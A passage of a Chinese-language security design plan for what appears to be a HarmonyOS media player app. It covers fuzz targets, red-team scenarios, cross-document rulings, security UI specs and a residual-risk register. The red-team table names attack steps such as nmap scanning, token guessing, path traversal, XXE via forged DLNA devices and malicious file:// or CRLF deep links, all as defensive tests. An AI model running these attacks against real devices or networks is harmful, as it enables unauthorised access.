| F-04 | MP4/MKV/TS | 截断、坏 box/EBML、超大 size、循环 | native demux harness（FFmpeg/AVDemuxer）ASan/UBSan | 24h 0 越界；内存上限 |
| F-05 | 代理 HTTP | 请求行/头/Range/路径/方法 | `ffuf`/自研 Python + 属性测试 | 0 500；全部 4xx；无越权 |
| F-06 | 深链/URI | percent/Unicode/CRLF/NUL/超长 | Hypium + `aa start` 脚本 | 0 崩溃；0 文件读 |
| F-07 | SMB PDU | 畸形 NextCommand/iovec/长度 | libsmb2 harness（ASan） | 0 越界；CVE-2025-57632 回归 |
| F-08 | 文件名/编码 | GBK/Big5/Shift-JIS/emoji/RTL | Hypium | 不乱码；不越界；不注入 |
| F-09 | token/base64 | 错长度/非字母表/超长 | 单测 | 401；无异常 |
| F-10 | 字体 | 畸形 TTF/超大/表循环 | FreeType harness | 0 崩溃；失败即丢弃 |

### 5.5 红队场景（RT-01..RT-08）

> 场景与主责 ID：RT-01 → C-12/X-08；RT-02 → X-09/N-10；RT-03 → C-05/C-12；RT-04 → K-26/K-25/S-13/S-14/L-17；RT-05 → X-12/G-27；RT-06 → X-07/N-01；RT-07 → X-11/K-40；RT-08 → T-08/X-06。

| ID | 场景 | 步骤 | 成功标准（防守方） | 证据 |
|---|---|---|---|---|
| RT-01 | 同网段攻击者 | `nmap` 找端口 → 无 token/猜 token → 路径穿越 → Range 洪泛 | 端口只在 cast 时开；全部 4xx；无文件读；无 fd 泄漏 | pcap+日志+`hidumper` |
| RT-02 | 恶意 DLNA 设备 | 伪造 SSDP → 恶意 XML/XXE → LOCATION 指向元数据 → 1000 包洪泛 | 无文件读；无 SSRF；设备数受限；UI 可用 | pcap+日志 |
| RT-03 | 恶意投屏接收端 | 记录 mediaUri → 会话内重放 → 请求目录/路径 → 会话结束再试 | 会话内只能拉已登记源；结束 401；无目录 | pcap |
| RT-04 | 恶意媒体包 | MP4/MKV/TS/字幕/字体/NFO 混合 | 不崩溃；不读文件；不 OOM；错误可解释 | 崩溃/内存/日志 |
| RT-05 | 恶意应用 | 深链 `file://`、`smb://u:p@`、CRLF、超长、双重编码 | 全部拒绝；无副作用 | 响应+截图 |
| RT-06 | 恶意 Wi-Fi/门户 | 强制门户/302 降级/自签证书/DNS rebinding | 明文拦截；证书错误；不降级；pin 生效 | pcap+截图 |
| RT-07 | 供应链 | 替换 `.so`（签名应阻止）/SBOM 造假/GPL 符号混入 | 安装失败/校验失败/CI 阻断 | 安装日志+CI |
| RT-08 | 内鬼/诊断 | 分享诊断包/备份/日志/多任务缩略图 | 无凭据/无路径/无 token/隐私内容隐藏 | 包扫描+截图 |

### 5.6 E/D/C 证据要求

| 等级 | 必填字段 | 安全专项 | 归档 |
|---|---|---|---|
| E | 构建 ID、模拟器镜像/API、执行人、日期、用例 ID、期望/实际、日志片段、截图/响应 | 攻击输入、拒绝证据、无副作用证明 | `evidence/SEC-xxx/`（仓库外或 CI artifact） |
| D | 上述 + 设备型号/芯片/API、网络拓扑（同 LAN/AP 隔离）、pcap/iperf、5 次中位数（如适用） | 同网段攻击、真实接收端/DLNA、锁屏/多任务 | 证据包 + 报告 |
| C | 能力探测输出、设备/系统版本、官方文档条目 | 不把“探测到”当“已支持”；不把“未复现”当“无漏洞” | 探测日志 |

**负向测试原则**：安全用例的“通过”必须包含“攻击被拒绝的证据”，不能只写“未发现问题”。每个 P0 用例至少 5 次重复；每次发布前重跑 SEC-001..SEC-080 的 E 级子集。

## 6. 与 13 域文档及横向专题的交叉引用

### 6.1 域文档交叉引用矩阵

> 下表“已定的安全结论”指文档级设计口径，不是验收证据；G-T1/G-T2/G-T10 等仍 **OPEN**，见 `docs/GATES.md`。

| 文档 | 覆盖 ID（安全相关） | 该文档已定的安全结论 | 93 增补/裁决 | 测试 |
|---|---|---|---|---|
| 01-playback-engine.md | K-02/K-03/K-10/K-13/K-16/K-17 | 探测不记录 userinfo/header；重定向只 http/https、禁降级；FD 所有权单一；Engine C 网络输入校验；DRM 不绕过 | K-03 loader 的 `respondHeader` 不得回显上游敏感头；K-16 网络栈必须可取消/超时；K-17 投屏/录制 DRM 禁止 | SEC-046/048/061 |
| 02-formats-codecs.md | K-18..K-29（K-25/K-26） | 不支持格式给原因；容器探测设上限；DV/HDR 不绕过 DRM | 明确 MP4/MKV/TS 解析上限（4.6）；恶意容器 fuzz（F-04）；DV P5 拒绝 | SEC-061/062 |
| 03-video-render-sync.md | K-30/K-31/K-34/K-35 | 零拷贝不读回；GLES 仅 SDR/非 DRM/非 HDR；截图走受支持路径 | 截图/录屏 DRM 与隐私锁联动；Surface 不因安全失败降级为读回 | SEC-059/074 |
| 04-audio.md | A-01/A-04/A-05/A-13/A-14 | 拔耳机暂停；后台音频锁屏隐私；不做 DRM 音频导出 | 通知/锁屏元数据可隐藏（X-03）；A-13 不因安全遮罩中断音频 | SEC-073 |
| 05-subtitles.md | S-01..S-17（S-13/S-14/S-15/S-17） | 字幕不可信；XML 禁 DTD/实体；ASS 字体 M1 忽略；libass 沙箱；TTML 限深/限长 | 字体 fuzz（F-10）；字幕搜索下载仅 HTTPS；AI 翻译不传媒体/路径 | SEC-063/064/065 |
| 06-player-ui-gestures.md | G-13/G-14/G-15/G-17/G-18/P-14/P-18 | 分享不导出 DRM；错误态脱敏；诊断入口；截图限制 | 分享 token 一次性；外部打开确认；信息面板不显示 token | SEC-057/058/059 |
| 07-media-library-files.md | L-01..L-21（L-04/L-13/L-14/L-17/L-18/L-20） | Picker/沙箱复制；隐私目录六出口；M3U 路径不直开；NFO 禁实体；Wi-Fi 传输 token/TTL | L-18 文档已改具体 LAN IP（F-04）；代码/真机未验收（G-E5）；上传路径/大小/并发；备份不含凭据 | SEC-066/067/068/069..072 |
| 08-network-sources.md | N-01..N-18（N-05/N-06/N-08/N-09/N-10/N-11/N-18） | URL scheme allowlist；header 校验；重定向；SSRF 预检；认证矩阵；代理边界 | SMB 上游必须 libsmb2，不得走 curl（F-10）；DLNA 无认证；诊断脱敏 | SEC-045..052 |
| 09-cast-background-pip.md | C-01..C-18（C-05/C-06/C-07/C-12/C-15/C-16） | mediaUri 必填；本地/鉴权源走代理；token/TTL/并发/结束即停；DLNA 无认证；遥控配对 | **TTL 统一 2h（F-01）**；路径格式统一（F-02）；并发常量统一（F-03）；Cast+ IP 不可预知不绑 IP | SEC-020/031..036 |
| 10-app-shell-adaptive.md | G-21..G-27/C-17/C-18 | 深链/Want 校验；状态恢复；多窗口；设置导入不含密码 | 恢复 `wantParam` 重新校验；多窗口遮罩独立；TV 不承诺 | SEC-053..060/073/074 |
| 11-security-privacy.md | X-01..X-12 | 权限矩阵；Asset；日志；TLS；代理/DLNA/SMB；CVE/SBOM；深链 | 本文是 X-13/X-14 的展开；修正 11 的 TTL/路径/并发/CPU 口径（F-01..F-03/F-08） | 全部 |
| 12-build-native.md | K-36..K-40 | pin/SBOM/CI/签名；LGPL 重链接；`--disable-network` 冲突；16KB | 供应链门禁与 secret 管理；签名私钥不入库；Release 后门扫描 | SEC-077..080 |
| 13-testing-accessibility-i18n.md | T-01..T-15（T-06/T-08/T-10/T-14/T-15） | 证据字段；诊断脱敏；测试钩子仅 debug；合规边界 | 安全用例并入 T-06 证据；T-15 错误注入含恶意输入；VIBRATE 权限冲突（F-09） | SEC-037..044/075/076 |

### 6.2 对 90-motion-design-system.md / 91-visual-effects.md（动效/视觉，已产出）的输入

> 90/91/92/93/94 均已产出（2026-11-10）；90 §2.2/91 §7 已登记统一 token。以下为 93 的硬输入；90/91 采用处必须保持数值一致。

- 安全界面不允许“炫技”：权限说明、明文警告、证书错误、隐私锁、投屏代理状态、DLNA 确认、外部打开确认、诊断导出、儿童模式。
- 统一 token 建议见 7.1；所有曲线/时长必须来自 90 的 token 表，不得在页面里写魔法数。
- 播放态禁止 blur/材质/点光源/流光覆盖安全警告；警告文字必须在任何背景上可读（对比度 ≥4.5:1）。
- 安全控件的层级高于 OSD/字幕/手势层；锁屏/隐私遮罩高于应用内 Navigation 与播放器；系统 PiP 是应用 z 序之外的系统窗口，不能声称“遮罩覆盖 PiP”。
- 减少动效：只保留 ≤100ms 淡入/0ms 切换与颜色变化；不抖动、不缩放、不循环呼吸。
- 触觉：最多一次轻震（PIN 第 5 次错误/上传完成），必须遵循系统触觉开关；无音效；权限拒绝不震动。
- API 门控：`uiMaterial` @26、`hdsMaterial` @23 不得用于安全文字背景；API20 回退纯色/半透明；`setWindowPrivacyMode` @9 可用于锁屏。
- 性能预算：安全动效 ≤1% GPU、60fps、锁屏内存 <10MB、首帧 <150ms；不得因 blur 导致播放掉帧。

### 6.3 对 92-performance.md（v1.2，已对齐）的输入

> 代理预算以 92 §3.3 `PB-CAST-03` 与 §6.11 X-08 为准：目标 20MB/s、CPU 5%、内存 32MB；护栏 15MB/s、8%、48MB；失败 <10MB/s、12%、64MB。93 不另立更松的口径。

| 指标 | 预算 | 方法 | 证据 |
|---|---|---|---|
| 代理吞吐 | 目标 20MB/s（1080p 20Mbps/4K 60Mbps）；护栏 15MB/s；失败 <10MB/s | iperf/真实片源 + `hidumper`/Profiler | D 未验收 |
| 代理 CPU/内存 | 目标 <5% / 32MB；护栏 8% / 48MB；失败 12% / 64MB | SmartPerf/Profiler | D |
| 代理 P99 TTFB | <200ms（LAN） | 埋点 + 抓包 | D |
| 代理 2h soak | 0 fd 泄漏；内存增长 <10% | `hidumper` 每 10min | D |
| token 生成/比较 | <5ms / <1ms | 单测 | E |
| XML 解析 | 100 设备 <100ms；1MB <100ms；XXE 拒绝 <1ms | PerfTest/埋点 | E |
| 日志 | <1% CPU；单条 <1ms；环形 512KB；导出 <2s/10MB | 埋点 | E |
| PBKDF2 | 210k <400ms（后台） | 单测/PerfTest | E |
| 锁屏首帧 | <150ms | 录屏/埋点 | E/D |
| 深链解析 | <5ms | 单测 | E |
| 安全 UI 动画 | ≤1% GPU；60fps | Profiler | E |
| SBOM/CVE 扫描 | <10min | CI | E |

### 6.4 对 94-test-matrix.md（v1.2，已对齐）的输入

- 安全用例按 SEC-001..SEC-080 并入回归；P0 子集每次发布必跑。
- 与 94 的编号对齐：`TC-X08-001`/`TC-X09-001`/`TC-X10-001`/`TC-X12-001`/`TC-C12-001` 覆盖本文 SEC-001..036/053..060 的主干；94 作为验收套件编号源，93 的 SEC 保留为安全细分用例，冲突时以 94 的 TC 编号对外、SEC 作为证据索引。
- 94 §10.7 的 `TC-X13-001`/`TC-X14-001` 是本文的验收出口；当前 `TC-X14-001` 的“P0 清零”尚未满足（D 项未验收、真机渗透/供应链/法务 P0 未关闭）。文档级独立审核已执行（`docs/REVIEWS.md`）；94 已按 93 v1.1 回填。
- soak 叠加：代理 2h + 1000 次恶意请求 + token 过期/重放 + 断网；观察 fd/内存/端口残留。
- 错误注入：恶意 XML/MP4/字幕/字体/深链/重定向/自签证书/DNS rebinding。
- 设备矩阵：同 LAN 的 PC 攻击机、Cast+ TV、DLNA TV/音箱、AP 隔离路由器、2in1 多窗口。
- 证据字段与 T-06 统一：构建 ID/设备/API/芯片/片源 SHA-256/网络 profile/执行人/日期/用例 ID/期望/实际。
- 红队每里程碑一次 RT-01..RT-08；P0 未关闭不得发布。

### 6.5 跨文档冲突与裁决（F-01..F-13）

| ID | 冲突 | 文档 | 裁决（93 口径） | 严重度 | 行动 |
|---|---|---|---|---|---|
| F-01 | 投屏 token TTL：11 旧值与 09 的 ≤2h 不一致 | 11 X-08 / 09 C-05/C-12 | **统一 2h**；空闲 90s；Wi-Fi 传输 30min 独立 | P1 | 文档已统一 11 X-08（2026-11-10）；G-T10 OPEN |
| F-02 | 代理路径：11 旧前缀与 09 的 `/s/<token>/<assetId>/<sanitized-name>` 不一致 | 11 X-08 / 09 C-05 | **统一 `/s/<token>/<assetId>/<sanitized-name>`**；文件名只用于显示，不映射文件系统 | P1 | 文档已统一 11/09；G-T10 OPEN |
| F-03 | 并发：11 全局 8/每 token 4；09 总 16/并发 4；08 并发 4；92 并发 4 | 11/09/08/92 | 以本文 §4.1.6 的并发项为准 | P2 | 文档已统一 11/09/08/92；CI/真机证据见 G-T10（OPEN） |
| F-04 | Wi-Fi 传输绑 `0.0.0.0`；代理要求具体 LAN IP | 07 L-18 / 11 X-08 / 09 C-12 | **改为具体 LAN IP**；若保留 any，必须每请求来源校验 + 书面风险接受 | P1 | 文档已修（07 L-18 绑具体 LAN IP）；代码/真机证据仍 OPEN（G-E5） |
| F-05 | L-18 token 放 query；代理 token 放 path/不进日志 | 07 L-18 / 11 X-08 | query 可接受但必须：CSP 禁第三方、无 Referer 外链、日志脱敏；优先改 path/header | P2 | 保留残余；07 已限制 CSP/日志 |
| F-06 | libcurl 版本：11 8.19.0+；12 8.23.0 | 11 X-11 / 12 0.2 | **12 为构建值 8.23.0**；11 为最低基线；CVE 表按 8.23.0 重扫 | P2 | **已修** 11 注 |
| F-07 | NFO 解析“XmlPullParser 默认安全”待确认；TTML 明确 `supportDoctype:false` | 07 L-17 / 05 S-13 | **所有 XML 入口统一预扫描拒 DOCTYPE/ENTITY**，不依赖默认行为 | P1 | 文档已加 07/08/11（预扫描 + supportDoctype:false）；证据见 G-E6（OPEN） |
| F-08 | 代理 CPU：11 <5%；09 <10%；92 三档 5%/8%/12% | 11 X-08 / 09 C-12 / 92 X-08 | 以 92 §3.3 的 `PB-CAST-03` 为准。本文 §4.1.6 引用该预算 | P2 | 文档已统一 09/11；G-T10（OPEN） |
| F-09 | 触觉需要 `VIBRATE`，但 11 权限矩阵未列 | 13 T-08 / 11 X-01 | 已核实 `ohos.permission.VIBRATE` 为 system_grant/normal、since 7（SDK 26 `PermissionDefinitions.json`）；**若保留触觉，必须在 X-01 声明**，否则去掉触觉 | P1 | 文档已修（11 X-01 声明 VIBRATE）；代码/真机证据仍 OPEN（G-E5；构建期权限证据见 G-T9） |
| F-10 | 09 C-05 写“SMB 上游用 libcurl”；12 的 curl `--disable-smb`，11 明确不用 curl SMB | 09 C-05 / 11/12 | **SMB 上游只用 libsmb2**；libcurl 只做 HTTP/WebDAV | P1 | 文档已改 09 C-05；SMB 启用仍受 G-E2（OPEN）约束 |
| F-11 | 11 说“代理为 8 连接”，09 说“Range 单块 8MB”；11 说“单次写 256KB” | 11/09 | 不冲突：8MB 是 Range 块，256KB 是 socket 写块；文档写清单位 | P2 | 注 |
| F-12 | 09 C-05 说 HLS 分片重写；08 说 HLS 公共源不需要代理 | 09/08 | 不冲突：公共 HLS 不代理；投屏/鉴权 HLS 才重写；重写必须覆盖所有分片/密钥 | P1 | 补 09 |
| F-13 | 安全界面动效：11 X-01/X-02 写 250ms/120ms；92 §12.1/94 §7.1 基线为 300ms/100ms/0ms | 11/92/94 | **以 92/94 为基线**；93 只做映射；90 定稿时统一 11 的数值 | P2 | 修 11/93 |

> 上述 F 项是本次自审的新发现（不是既有 review 结论）。F-01/F-02/F-04/F-07/F-09/F-10/F-12 的文档口径已修；F-03/F-08/F-13 为口径统一项。所有代码/真机证据仍 OPEN，实现必须按 93 的裁决执行。

## 7. 安全 UX / 动效 / 视觉规格（供 90/91）

> 90/91 已产出；92 §12.1 与 94 §7.1 已给出项目 motion 基线。以下安全界面规格以 90/92/94 为基线、以 11/05/07/09 的 UI 场景为依据；本节映射并入 90 的统一 token 表并保持单一事实源（见 F-13）。

### 7.1 安全动效 token（映射到 92/94 基线）

> 90 §2.2 已固定项目动效基线（`motion.*`），92 §12.1 与 94 §7.1 引用同一 token。**安全界面不另立曲线**：下表只做映射，若与 90/92/94 冲突，以 90/92/94 为准；11 的 250ms/120ms 已按 90 登记为场景覆盖。触觉/音效仍由本文约束。

| 安全 token | 映射到基线 | 用途 | 依据 |
|---|---|---|---|
| `sec.sheet.enter` | `motion.panel` 300ms + `motion.standard`（不写 spring）；`motion.spring` 统一 0.86 且无 duration | 权限说明/外部打开确认底部半模态 | 92/94；11 的 250ms 已按 90 登记为场景覆盖 |
| `sec.scrim.fade` | 150ms linear（无独立基线，保持） | 半模态遮罩 | 11 X-01 |
| `sec.page.fade` | 完整 300ms `motion.duration.expressive`；减少 `motion.reduce` 100ms/0ms | 首启/隐私页 | 92/94；11 的 120ms 待统一 |
| `sec.banner.enter` | 150ms（`motion.exit` 时序） | 不安全连接/投屏失败 | 11 X-07/09 C-06 |
| `sec.banner.exit` | 150–200ms（`motion.exit`） | 同上 | 09 C-06 |
| `sec.lock.fade` | `motion.normal` 200ms | 隐私锁出现 | 11 X-03/94 §7.1 |
| `sec.shake` | 240ms，3 次，±4vp，linear | PIN 错误 | 11 X-03 |
| `sec.status.dot` | 150ms 过渡 | 代理状态点 | 11 X-08 |
| `sec.toast` | `motion.toast.duration` 1500ms，150ms 进/出 | 安全提示 | 94 §7.1/13 T-08 |
| `sec.progress` | 200ms/次更新 | 诊断导出 | 13 T-08 |
| `sec.device.item` | `motion.list.item` 200ms + 8vp | DLNA 设备项 | 94 §7.1 |
| `sec.upload.item` | `motion.fast` 100ms | Wi-Fi 传输收件箱 | 94 §7.1/07 L-18 |
| `sec.breath` | 1.2s 循环（减少动效时静态） | Wi-Fi 传输运行指示 | 07 L-18 |
| `sec.haptic.light` | 1 次轻震 | PIN 第 5 次错误/上传完成 | 11/13；`ohos.permission.VIBRATE`（system_grant/normal，since 7）已核实，启用需在 X-01 声明 |

### 7.2 安全界面规格

| 界面 | 层级 | 视觉 | 动效 | 触觉/音效 | 降级 | 验收 |
|---|---|---|---|---|---|---|
| 权限说明 | 底部半模态，高于播放器/导航 | 标题+数据去向+主/次按钮；无恐吓色 | 300ms `motion.panel`；遮罩 150ms | 无 | 减少动效改 100ms/0ms（`motion.reduce`） | 截图 320/600/840vp；拒绝后可恢复 |
| 明文 HTTP 警告 | L3 z30 顶部持久 banner（与 OSD 控件同层，布局避开控件；低于 L5 面板） | 黄/橙条；说明“仅本次继续”；无“永久忽略” | 150ms 进入；不自动消失 | 无 | 高对比模式加深边框 | 截图+点击“仅本次”后行为 |
| 证书错误 | 错误页/详情 | 原因+指纹；红色仅用于危险标签 | 150ms 淡入 | 无 | 纯文本展开 | 自签/过期/错域名三例 |
| 隐私锁 | 全屏 overlay（L6 z60），覆盖应用内 Navigation/播放器；系统 PiP 不在应用 z 序内 | 纯色/半透明背景；不显示媒体标题/封面；禁止截屏 | 200ms 淡入 | 第 5 次错误轻震 | 减少动效只变色/文案 | 锁屏/多任务缩略图/分屏 |
| PIN 错误 | 锁屏内 | 抖动+计数+退避文案 | 240ms 3 次 | 1 次轻震 | 只变色 | 5 次后 30s 禁止 |
| 代理状态 | 投屏面板/设置 | 绿/灰点+“局域网代理已开启”；不显示 token | 150ms | 无 | 静态点 | 开关/停止/断网 |
| DLNA 设备确认 | 半模态/列表项 | 设备名纯文本+来源 IP+“连接” | 200ms `motion.list.item` | 无 | 静态 | 恶意设备名不执行 |
| 外部打开确认 | 半模态 | 来源应用+主机/文件名+“打开/取消”；危险 URL 红标签 | 300ms `motion.panel` | 无 | 100ms/0ms（`motion.reduce`） | 深链模糊测试 |
| 诊断导出 | 设置页/半模态 | 内容清单+隐私提示+“基础/详细” | 进度 200ms | 完成轻震（可选） | 无 | 解包扫描 |
| 儿童模式 | 全屏/设置 | 独立主题色；退出需 PIN | 150ms | 无 | 静态 | 深链/删除/分享/投屏拦截 |

### 7.3 API 门控与设备降级

| 能力 | @since | API20 行为 | 降级 | 备注 |
|---|---|---|---|---|
| `window.setWindowPrivacyMode` | 9 | 可用 | 不可用时锁屏页纯色遮罩 | `PRIVACY_WINDOW` system_grant |
| `isCleartextPermitted` | 18 | 可用 | API<18 只靠应用层 | 诊断用 |
| `AV_ERR_IO_CLEARTEXT_NOT_PERMITTED` | 23 | 不存在 | 应用层拦截；不依赖错误码 | 11/93 强调 |
| `6612007` 投屏明文 | 23 | 不存在 | 应用层拦截 | 09 |
| `verifyCertChain` | 26 | 不存在 | `certVerification` @11 | 预检 |
| `uiMaterial` | 26 | 不存在 | 纯色/半透明 | 安全文字禁用 |
| `hdsMaterial` | 23 | 不存在 | 纯色 | 安全文字禁用 |
| `getAuthLockState` | 22 | 不存在 | 应用退避 | X-03 |
| `asset.batchAdd` | 26 | 不存在 | 逐条 add | X-05 |
| `hdsEffect`/HdsVisualComponent | 18/20 | 部分 | 标准 ArkUI | 非唯一路径 |

- 设备降级：低端设备关闭 blur/材质/呼吸点；安全警告不因性能降级而消失，只改为静态；高对比/大字模式下所有安全控件不截断、可滚动。
- 播放态：禁止在视频上叠加 blur/光效；安全警告用实色条；投屏/PiP 时锁屏遮罩与隐私模式优先。

### 7.4 性能预算与验收方法

| 项 | 预算 | 方法 | 通过 |
|---|---|---|---|
| 安全动效 GPU | ≤1% | Profiler/SmartPerf 播放态 | 不抢帧；掉帧 <1% |
| 安全 UI 帧率 | 60fps | 录屏/帧率工具 | 无 >32ms 帧 |
| 锁屏首帧 | <150ms | 录屏/埋点 | 5 次中位数 |
| 锁屏内存 | <10MB | `hidebug.getPss` | 无增长 |
| 降低动效 | 100ms 淡入 / 0ms 切换（`motion.reduce`） | 系统开关+UI 测试 | 无抖动/缩放 |
| 对比度 | 正文 ≥4.5:1；大字 ≥3:1 | 取色器/截图 | 深浅/AMOLED/高对比 |
| 大字 3.2x | 不截断、可滚动 | 模拟器七档+真机 | 关键按钮可见 |

### 7.5 Blur/材质/光效/层级（硬约束）

| 项 | 规格 | 理由/验收 |
|---|---|---|
| 半模态遮罩 | `rgba(0,0,0,0.30)`；淡入 150ms；**不 blur** | 保证警告文字可读；截图取色 |
| 锁屏遮罩 | `rgba(0,0,0,0.55)`；200ms 淡入；**不 blur** | 防肩窥；多任务缩略图检查 |
| 材质 | 安全文字背景只用实色；`uiMaterial` @26 / `hdsMaterial` @23 仅可用于装饰背景，且必须有不透明 fallback；API20 纯色 | 材质在低端/高对比下不稳定；逐 API 门控 |
| Blur | 播放态 `blur(0)`；非播放态装饰背景 ≤12vp，且不得位于警告文字后方；低端设备 0 | 播放态 GPU 预算；Profiler 验证 |
| 光效 | 禁止点光源/流光/渐变描边用于警告、锁屏、权限、证书错误；仅代理状态点与上传呼吸点可用 | 防误导演示；视觉审计 |
| 层级（语义） | 对齐 94 §7.2：L0 视频 z0 < L1 字幕 z10 < L2 OSD scrim z20 < L3 OSD 控件 z30 < L4 手势 HUD z40 < L5 面板/半模态 z50 < L6 对话框/错误/权限/隐私锁 z60 < L7 Toast/诊断 z70；L8 PiP/系统窗口由系统管理。隐私锁出现时清除 L7 Toast，避免盖住锁屏；系统弹窗（userAuth/share/cast picker）不自绘 | 防遮挡/点击穿透；UI 测试 |
| 颜色 | 警告 light `#FFF4E5` 底/`#E68A00` 边/`#1A1A1A` 字；dark `#3A2A12` 底/`#FFB74D` 边/`#FFFFFF` 字；危险 `#D32F2F`；成功 `#2E7D32`；不得仅靠颜色表达状态 | 对比度 ≥4.5:1；色盲检查 |
| 高对比/大字 | 边框 2vp；文字不截断；可滚动；按钮 ≥48vp | 3.2x 字体矩阵 |
| 音效 | 安全界面**无音效**；不使用提示音掩盖错误 | 防惊扰/防社会工程 |
| 触觉 | 仅 `sec.haptic.light`；遵循系统触觉开关；权限拒绝不震动 | 已核实 VIBRATE；用户可关 |
| 验收方法 | 320/600/840/1440vp、深浅/AMOLED/高对比、3.2x 字体、减少动效、API20/23/26 各一台；截图 + 取色 + Profiler | 见 7.4 |

## 8. 个人使用/内部分发边界与残余风险

### 8.1 边界声明

- 分发形态：个人使用/内部测试 HAP；不上架华为应用市场；不对外承诺“安全/全格式/全设备”。
- 安全目标：防同网段未授权访问、防凭据泄露、防任意文件读、防解析器崩溃/DoS、防 DRM/隐私内容外泄；**不承诺**抵御有 root/物理接触/系统级恶意软件的攻击者。
- 合规目标：LGPL 义务、SBOM/CVE、隐私最小化、权限最小化；**个人使用不等于永久豁免**，上架/商用必须重做威胁模型、隐私政策、渗透测试、许可证评审。
- 证据诚实：无真机项标“未验收”；未执行独立 review 的项不得写成“已复核”；不把“未复现”写成“不存在”。

### 8.2 残余风险台账

| ID | 风险 | 影响 ID | 可能性 | 后果 | 处置/接受 | 关闭条件 |
|---|---|---|---|---|---|---|
| R-01 | 无真机，代理/DLNA/投屏/锁屏 D 项未验收 | C-12/X-08/X-09/X-03 | 高 | 高 | 所有 D 项标未验收；M1.5 补 | 真机证据包 |
| R-02 | LAN HTTP 代理可被同网段嗅探/重放（无 TLS） | C-12/X-08 | 中 | 中 | token+TTL+只 LAN+用户提示；可选 TLS 待验证 | 评估自签 TLS/接收端兼容 |
| R-03 | DLNA 无认证，设备可伪造 | N-10/C-07 | 高 | 中 | 来源 IP 展示+确认+只读 | 产品接受 |
| R-04 | 接收端可能记录/转发 token | C-12 | 中 | 中 | 短 TTL/并发/结束即停 | 无法根除；接受 |
| R-05 | AVPlayer 无自定义 CA/pinning | X-07 | 中 | 中 | 高风险源走 loader/libcurl；待验证 | 官方能力确认 |
| R-06 | API20 无明文错误码，应用层拦截可能漏 | X-07 | 中 | 中 | 统一 `assertCleartextAllowed`；测试矩阵 | API20 真机回归 |
| R-07 | FFmpeg/curl/libsmb2 新 CVE | X-11 | 高 | 高 | pin+SBOM+扫描+季度复查 | 每次升级 |
| R-08 | `--disable-network` 与 RTSP/RTMP 冲突 | K-16/X-11 | 高 | 中 | P0 裁决；不启用网络前不承诺 | 架构裁决 |
| R-09 | HAP 签名 vs LGPL 重链接 | X-11/K-40 | 中 | 高（法律） | 提供源码/对象/脚本；法务确认 | 书面结论 |
| R-10 | 07 L-18 绑 0.0.0.0 | L-18 | 中 | 高 | 文档已改具体 LAN IP（F-04）；代码/蜂窝不可达测试仍待 M2（G-E5） | 代码+真机测试 |
| R-11 | Native 库日志绕过 HYLog | X-06/K-37 | 中 | 中 | 统一 callback；Release 扫描 | 逐库验证 |
| R-12 | coredump 系统策略不可控 | X-06 | 低 | 高 | 不申请权限；setrlimit；Release 无符号 | 真机验证 |
| R-13 | 测试后门误入 Release | T-15/K-40 | 低 | 高 | 条件编译+扫描+CI | 每次发布 |
| R-14 | 无独立安全 review/渗透 | X-13/X-14 | 高 | 中 | 本文自审；M2 前独立 review | review 记录 |
| R-15 | 隐私锁元数据锁不等于加密 | X-03/X-04 | 中 | 中 | 文案明确；文件级加密 M3 评估 | 产品接受 |
| R-16 | 字体/字幕第三方库许可证与 CVE | S-14/X-11 | 中 | 中 | LGPL/字体授权；FreeType 更新 | 构建/扫描 |
| R-17 | 投屏 HLS 重写遗漏密钥/绝对 URL | C-05 | 中 | 中 | 全量重写+测试 | SEC-034 |
| R-18 | 诊断包被用户主动分享 | T-08/X-06 | 中 | 中 | 二次脱敏+预览+提示 | 产品接受 |

### 8.3 未来上架的增量要求

1. 正式隐私政策/第三方 SDK 清单/数据流图；2. 权限重新对账（含 `VIBRATE` 等）；3. 独立渗透测试与红队报告；4. LGPL 重链接法律意见；5. 应用市场安全扫描/签名/隐私标签；6. 儿童模式/家长控制合规；7. 证书固定/CA 策略；8. 漏洞响应流程/SBOM 对外；9. 账号/云同步（若做）重做威胁模型；10. 删除“个人使用”假设下的所有弱化项。

## 9. 实施顺序与里程碑门禁

| 顺序 | 工作 | 依赖 | 门禁 |
|---:|---|---|---|
| 1 | INV-01..INV-22 写成可执行断言；SEC-001..080 骨架 | 本文 | 用例可运行 |
| 2 | X-05/X-06/X-07 基础：Asset/日志/TLS | X-01 | 凭据不落盘；日志脱敏；HTTP 默认拦截 |
| 3 | X-08 代理（与 C-05/C-12 联调） | X-05/X-07 | SEC-001..020 P0 通过 |
| 4 | X-09 DLNA、X-10 SMB | X-07/X-08 | SEC-021..030、SMB 认证用例 |
| 5 | C-05/C-12 投屏 token/回滚 | X-08 | SEC-031..036 |
| 6 | X-12 深链/分享 | X-03/X-05 | SEC-053..060 |
| 7 | X-11 SBOM/CVE/许可证 | 构建流水线 | SEC-077..080 |
| 8 | T-08/T-15 诊断/测试设施 | X-06 | SEC-037..044/075/076 |
| 9 | 红队 RT-01..RT-08 | 真机/测试网 | P0 全关闭 |
| 10 | 独立 review/渗透 | 全部 | X-13/X-14 关闭 |

### 9.1 里程碑安全 exit criteria

| 里程碑 | 必须完成（E） | 允许“未验收”（D/C） | 禁止 |
|---|---|---|---|
| M1-C | X-06 日志；X-07 cleartext/TLS 错误路径；X-12 深链/分享；X-05 Asset 基本存取；SEC-037..060 的 E 子集；INV-01..INV-22 断言 | 真机锁屏/生物识别/后台/投屏/代理 | 用模拟器证明 D；对外称“安全” |
| M1.5 | 上述 + 真机锁屏/多任务缩略图/后台/权限拒绝/证书错误 | 代理/DLNA/SMB 吞吐（M2） | 用单次运行代替 5 次中位数 |
| M2 | X-08/X-09/X-10/X-11/C-12 的 SEC-001..036、SEC-077..080；RT-01..RT-04/RT-06/RT-07 | 真实接收端/路由器差异 | 未关闭 P0 发布；无 SBOM 发布 |
| M3 | DLNA server/遥控/跨设备的安全评审；C-15/C-16 | 第三方生态差异 | 默认开启 server/遥控 |

## 10. 待验证 / Spike（按优先级）

| 优先级 | 问题 | 影响 | 验证方法 | 关闭标准 |
|---|---|---|---|---|
| P0 | 无真机，代理/DLNA/投屏/锁屏 D 项全部未验收 | X-13/X-14/C-12/X-08/X-09 | 建立 phone/tablet/2in1 + Cast+ TV + DLNA + 同 LAN PC | 证据包 |
| P0 | ArkTS `TCPSocketServer` 吞吐/背压/并发是否支撑 4K 60Mbps | C-12/X-08 | 真机 iperf/真实片源；native server Spike | ≥20MB/s 目标/15MB/s 护栏；CPU 5%/8%/12%；内存 32/48/64MB（92 PB-CAST-03） |
| P0 | `app.json5` `securityConfig.domainSettings` 是否支持 IP/动态 LAN IP | X-07/C-12 | API20/26 真机抓包 | HTTP 代理/DLNA 可达且远程 HTTP 被拦 |
